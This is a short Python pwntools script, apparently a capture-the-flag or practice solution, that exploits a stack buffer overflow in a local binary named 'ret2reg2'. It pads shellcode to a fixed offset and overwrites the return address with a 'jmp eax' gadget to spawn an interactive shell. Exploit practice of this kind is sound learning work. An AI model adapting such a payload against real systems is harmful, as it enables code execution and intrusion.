#!/usr/bin/env python3
from pwn import *

elf = ELF('./ret2reg2', checksec=False)
sh = process(elf.path)

shellcode = asm(shellcraft.sh())
offset = 0x88 + 4
jmp_eax = 0x0804906b

assert len(shellcode) <= offset, 'Shellcode is too long'
payload = shellcode.ljust(offset, b'A') + p32(jmp_eax)
assert b'\n' not in payload, 'Payload contains newline, which gets treats as terminator'

sh.sendline(payload)
sh.interactive()
